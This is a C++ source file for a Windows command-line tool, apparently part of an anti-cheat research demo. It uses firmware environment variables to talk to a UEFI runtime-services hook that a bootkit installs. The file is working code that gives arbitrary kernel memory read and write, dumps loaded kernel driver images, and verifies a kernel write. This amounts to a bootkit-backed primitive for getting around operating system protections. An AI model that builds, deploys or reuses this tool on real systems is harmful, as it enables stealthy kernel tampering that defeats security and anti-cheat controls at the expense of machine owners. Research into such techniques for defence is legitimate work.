// Copyright VOLQUBIT Inc.
// For educational use only. Do not misuse.
// VOLQUBIT Inc. assumes no responsibility for any damages arising from the use of this code.

#include <windows.h>
#include <winioctl.h>
#include <psapi.h>

#include <cstdint>
#include <cstdio>
#include <cstring>
#include <cwchar>
#include <vector>

#include "../include/runtime_demo.h"
#include "../../kernel/include/acdemo.h"

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")

namespace {

constexpr wchar_t kGlobalVariableGuid[] =
    L"{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}";

bool EnablePrivilege(const wchar_t* name) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &token)) {
        return false;
    }
    LUID luid{};
    BOOL ok = LookupPrivilegeValueW(nullptr, name, &luid);
    TOKEN_PRIVILEGES privileges{};
    privileges.PrivilegeCount = 1;
    privileges.Privileges[0].Luid = luid;
    privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    if (ok) {
        ok = AdjustTokenPrivileges(
            token, FALSE, &privileges, 0, nullptr, nullptr);
    }
    const DWORD error = GetLastError();
    CloseHandle(token);
    return ok && error == ERROR_SUCCESS;
}

bool ReadPing(AcDemoRuntimeReply* reply, DWORD* attributes = nullptr) {
    *reply = {};
    DWORD actualAttributes = 0;
    const DWORD bytes = GetFirmwareEnvironmentVariableExW(
        ACDEMO_RUNTIME_VARIABLE,
        ACDEMO_RUNTIME_GUID_STR,
        reply,
        static_cast<DWORD>(sizeof(*reply)),
        &actualAttributes);
    if (attributes) *attributes = actualAttributes;
    return bytes == sizeof(*reply) &&
        reply->Magic == ACDEMO_RUNTIME_MAGIC &&
        reply->Version == ACDEMO_RUNTIME_VERSION;
}

bool RequireHook() {
    AcDemoRuntimeReply reply{};
    if (ReadPing(&reply)) return true;
    std::printf("runtime hook is not active (boot through bootkit.efi or preboot-runtime.efi)\n");
    return false;
}

int ShowPing() {
    std::printf("=== AcDemo UEFI Runtime Services probe ===\n");

    uint8_t secureBoot = 0;
    DWORD attributes = 0;
    const DWORD bytes = GetFirmwareEnvironmentVariableExW(
        L"SecureBoot", kGlobalVariableGuid,
        &secureBoot, sizeof(secureBoot), &attributes);
    if (bytes == sizeof(secureBoot)) {
        std::printf("pass-through  : SecureBoot=%u, attributes=0x%lX\n",
                    static_cast<unsigned>(secureBoot), attributes);
    } else {
        std::printf("pass-through  : SecureBoot read failed (error %lu)\n",
                    GetLastError());
    }

    AcDemoRuntimeReply reply{};
    DWORD replyAttributes = 0;
    if (!ReadPing(&reply, &replyAttributes)) {
        std::printf("demo lookup   : failed (error %lu)\n", GetLastError());
        std::printf("verdict       : synthetic runtime reply not present\n");
        return 2;
    }

    char magic[5] = {};
    std::memcpy(magic, &reply.Magic, sizeof(reply.Magic));
    std::printf("demo lookup   : %u bytes, attributes=0x%lX\n",
                static_cast<unsigned>(sizeof(reply)), replyAttributes);
    std::printf("  magic       : \"%s\" (0x%08X)\n", magic, reply.Magic);
    std::printf("  version     : %u\n", reply.Version);
    std::printf("verdict       : runtime GetVariable hook answered from Windows\n");
    return 0;
}

const char* StatusName(uint64_t status) {
    if (status == 0) return "EFI_SUCCESS";
    if (status == 0x8000000000000002ull) return "EFI_INVALID_PARAMETER";
    if (status == 0x8000000000000003ull) return "EFI_UNSUPPORTED";
    if (status == 0x8000000000000005ull) return "EFI_BUFFER_TOO_SMALL";
    return "failure";
}

void PrintHexDump(const uint8_t* data, uint32_t size) {
    for (uint32_t offset = 0; offset < size; offset += 16) {
        std::printf("  %04X: ", offset);
        const uint32_t line = size - offset < 16 ? size - offset : 16;
        for (uint32_t i = 0; i < line; i++) {
            std::printf("%02X ", data[offset + i]);
        }
        std::printf("\n");
    }
}

bool SubmitIo(const AcDemoIoRequest& request, AcDemoIoReply* reply) {
    *reply = {};
    constexpr DWORD kWriteAttributes = 0x7;
    if (!SetFirmwareEnvironmentVariableExW(
            ACDEMO_RUNTIME_IO_VARIABLE,
            ACDEMO_RUNTIME_GUID_STR,
            const_cast<AcDemoIoRequest*>(&request),
            static_cast<DWORD>(sizeof(request)),
            kWriteAttributes)) {
        std::printf("SetFirmwareEnvironmentVariableExW failed: error %lu\n",
                    GetLastError());
        return false;
    }

    DWORD attributes = 0;
    const DWORD bytes = GetFirmwareEnvironmentVariableExW(
        ACDEMO_RUNTIME_VARIABLE,
        ACDEMO_RUNTIME_GUID_STR,
        reply,
        static_cast<DWORD>(sizeof(*reply)),
        &attributes);
    if (bytes != sizeof(*reply)) {
        std::printf("GetFirmwareEnvironmentVariableExW failed: error %lu, %lu bytes\n",
                    GetLastError(), bytes);
        return false;
    }
    const bool valid =
        reply->Magic == ACDEMO_RUNTIME_IO_REPLY_MAGIC &&
        reply->Version == ACDEMO_RUNTIME_IO_VERSION &&
        reply->Operation == request.Operation &&
        reply->Size == request.Size &&
        reply->Address == request.Address;
    if (!valid) {
        std::printf("unexpected runtime IO reply (magic=0x%08X, version=%u)\n",
                    reply->Magic, reply->Version);
    }
    return valid;
}

bool ParseU64(const wchar_t* text, uint64_t* value) {
    wchar_t* end = nullptr;
    const unsigned long long parsed = std::wcstoull(text, &end, 0);
    if (end == text || *end != 0) return false;
    *value = parsed;
    return true;
}

int HexDigit(wchar_t c) {
    if (c >= L'0' && c <= L'9') return c - L'0';
    if (c >= L'a' && c <= L'f') return c - L'a' + 10;
    if (c >= L'A' && c <= L'F') return c - L'A' + 10;
    return -1;
}

bool ParseHexBytes(const wchar_t* text, uint8_t* data, uint32_t* size) {
    const size_t length = std::wcslen(text);
    if (length == 0 || (length & 1) != 0 ||
        length / 2 > ACDEMO_RUNTIME_IO_MAX) {
        return false;
    }
    for (size_t i = 0; i < length; i += 2) {
        const int high = HexDigit(text[i]);
        const int low = HexDigit(text[i + 1]);
        if (high < 0 || low < 0) return false;
        data[i / 2] = static_cast<uint8_t>((high << 4) | low);
    }
    *size = static_cast<uint32_t>(length / 2);
    return true;
}

bool ResolveDriverBase(const wchar_t* wanted, uint64_t* base) {
    DWORD needed = 0;
    if (!EnumDeviceDrivers(nullptr, 0, &needed) || needed == 0) return false;
    std::vector<LPVOID> drivers(needed / sizeof(LPVOID));
    if (!EnumDeviceDrivers(
            drivers.data(),
            static_cast<DWORD>(drivers.size() * sizeof(LPVOID)),
            &needed)) {
        return false;
    }
    for (size_t i = 0; i < needed / sizeof(LPVOID); i++) {
        wchar_t name[260] = {};
        if (!GetDeviceDriverBaseNameW(
                drivers[i], name,
                static_cast<DWORD>(sizeof(name) / sizeof(name[0])))) {
            continue;
        }
        if (_wcsicmp(name, wanted) != 0) continue;
        *base = reinterpret_cast<uint64_t>(drivers[i]);
        return true;
    }
    return false;
}

bool RunIo(
    uint32_t operation,
    uint64_t address,
    uint32_t size,
    const uint8_t* writeData,
    AcDemoIoReply* reply) {
    AcDemoIoRequest request{};
    request.Magic = ACDEMO_RUNTIME_IO_REQUEST_MAGIC;
    request.Version = ACDEMO_RUNTIME_IO_VERSION;
    request.Operation = operation;
    request.Size = size;
    request.Address = address;
    if (writeData) std::memcpy(request.Data, writeData, size);
    return SubmitIo(request, reply);
}

int ReadVirtual(uint64_t address, uint32_t size) {
    AcDemoIoReply reply{};
    if (!RunIo(AcDemoIoReadVirtual, address, size, nullptr, &reply)) return 2;
    std::printf("read          : 0x%016llX, %u bytes\n",
                static_cast<unsigned long long>(address), size);
    std::printf("EFI status    : 0x%016llX (%s)\n",
                static_cast<unsigned long long>(reply.Status),
                StatusName(reply.Status));
    if (reply.Status != 0) return 2;
    PrintHexDump(reply.Data, reply.Size);
    return 0;
}

int WriteVirtual(uint64_t address, const uint8_t* data, uint32_t size) {
    AcDemoIoReply reply{};
    if (!RunIo(AcDemoIoWriteVirtual, address, size, data, &reply)) return 2;
    std::printf("write         : 0x%016llX, %u bytes\n",
                static_cast<unsigned long long>(address), size);
    std::printf("EFI status    : 0x%016llX (%s)\n",
                static_cast<unsigned long long>(reply.Status),
                StatusName(reply.Status));
    return reply.Status == 0 ? 0 : 2;
}

int ScratchTest() {
    HANDLE device = CreateFileW(
        AC_USER_PATH, GENERIC_READ | GENERIC_WRITE, 0, nullptr,
        OPEN_EXISTING, 0, nullptr);
    if (device == INVALID_HANDLE_VALUE) {
        std::printf("cannot open %ls (error %lu). load acdrv.sys first\n",
                    AC_USER_PATH, GetLastError());
        return 2;
    }

    AC_RUNTIME_SCRATCH before{};
    AC_RUNTIME_SCRATCH after{};
    DWORD bytes = 0;
    if (!DeviceIoControl(
            device, IOCTL_AC_GET_RUNTIME_SCRATCH, nullptr, 0,
            &before, sizeof(before), &bytes, nullptr)) {
        std::printf("IOCTL_AC_GET_RUNTIME_SCRATCH failed: error %lu\n",
                    GetLastError());
        CloseHandle(device);
        return 2;
    }

    uint64_t target = 0xDEADBEEFCAFEBABEull;
    if (before.Value == target) target ^= 0x0102030405060708ull;

    std::printf("scratch       : 0x%016llX\n",
                static_cast<unsigned long long>(before.Address));
    std::printf("before        : 0x%016llX (via acdrv IOCTL)\n",
                static_cast<unsigned long long>(before.Value));

    uint8_t payload[sizeof(target)] = {};
    std::memcpy(payload, &target, sizeof(target));
    AcDemoIoReply reply{};
    if (!RunIo(
            AcDemoIoWriteVirtual, before.Address,
            static_cast<uint32_t>(sizeof(payload)), payload, &reply)) {
        CloseHandle(device);
        return 2;
    }
    std::printf("write         : 0x%016llX, %u bytes\n",
                static_cast<unsigned long long>(before.Address),
                static_cast<unsigned>(sizeof(payload)));
    std::printf("EFI status    : 0x%016llX (%s)\n",
                static_cast<unsigned long long>(reply.Status),
                StatusName(reply.Status));
    if (reply.Status != 0) {
        CloseHandle(device);
        return 2;
    }

    if (!DeviceIoControl(
            device, IOCTL_AC_GET_RUNTIME_SCRATCH, nullptr, 0,
            &after, sizeof(after), &bytes, nullptr)) {
        std::printf("IOCTL_AC_GET_RUNTIME_SCRATCH (after) failed: error %lu\n",
                    GetLastError());
        CloseHandle(device);
        return 2;
    }
    CloseHandle(device);

    std::printf("after         : 0x%016llX (via acdrv IOCTL)\n",
                static_cast<unsigned long long>(after.Value));
    const bool ok =
        after.Address == before.Address && after.Value == target;
    std::printf("verdict       : %s\n",
                ok ? "kernel memory write verified by the kernel driver"
                   : "scratch value did not change as expected");
    return ok ? 0 : 2;
}

}

int wmain(int argc, wchar_t** argv) {
    std::setvbuf(stdout, nullptr, _IONBF, 0);
    if (!EnablePrivilege(SE_SYSTEM_ENVIRONMENT_NAME)) {
        std::printf("SeSystemEnvironmentPrivilege is not available. run as administrator.\n");
        return 1;
    }
    EnablePrivilege(SE_DEBUG_NAME);

    if (argc == 1 || _wcsicmp(argv[1], L"ping") == 0) return ShowPing();
    if (!RequireHook()) return 2;
    std::printf("=== AcDemo UEFI Runtime Services kernel I/O ===\n");

    if (_wcsicmp(argv[1], L"read-va") == 0 &&
        (argc == 3 || argc == 4)) {
        uint64_t address = 0;
        uint64_t size = 16;
        if (!ParseU64(argv[2], &address) ||
            (argc == 4 && !ParseU64(argv[3], &size)) ||
            size == 0 || size > ACDEMO_RUNTIME_IO_MAX) {
            std::printf("usage: runtime-probe.exe read-va <hex-va> [size 1..1024]\n");
            return 1;
        }
        return ReadVirtual(address, static_cast<uint32_t>(size));
    }

    if (_wcsicmp(argv[1], L"write-va") == 0 && argc == 4) {
        uint64_t address = 0;
        uint8_t data[ACDEMO_RUNTIME_IO_MAX] = {};
        uint32_t size = 0;
        if (!ParseU64(argv[2], &address) ||
            !ParseHexBytes(argv[3], data, &size)) {
            std::printf("usage: runtime-probe.exe write-va <hex-va> <hexbytes 1..1024>\n");
            return 1;
        }
        return WriteVirtual(address, data, size);
    }

    if (_wcsicmp(argv[1], L"read-module") == 0 &&
        (argc == 3 || argc == 4)) {
        uint64_t base = 0;
        uint64_t size = 16;
        if ((argc == 4 && !ParseU64(argv[3], &size)) ||
            size == 0 || size > ACDEMO_RUNTIME_IO_MAX) {
            std::printf("usage: runtime-probe.exe read-module <driver.exe> [size 1..1024]\n");
            return 1;
        }
        if (!ResolveDriverBase(argv[2], &base)) {
            std::printf("kernel module not found: %ls\n", argv[2]);
            return 2;
        }
        std::printf("module        : %ls @ 0x%016llX\n",
                    argv[2], static_cast<unsigned long long>(base));
        return ReadVirtual(base, static_cast<uint32_t>(size));
    }

    if (_wcsicmp(argv[1], L"scratch-test") == 0 && argc == 2) {
        return ScratchTest();
    }

    std::printf("usage:\n");
    std::printf("  runtime-probe.exe [ping]\n");
    std::printf("  runtime-probe.exe read-va <hex-va> [size]\n");
    std::printf("  runtime-probe.exe write-va <hex-va> <hexbytes>\n");
    std::printf("  runtime-probe.exe read-module <driver.exe> [size]\n");
    std::printf("  runtime-probe.exe scratch-test\n");
    return 1;
}
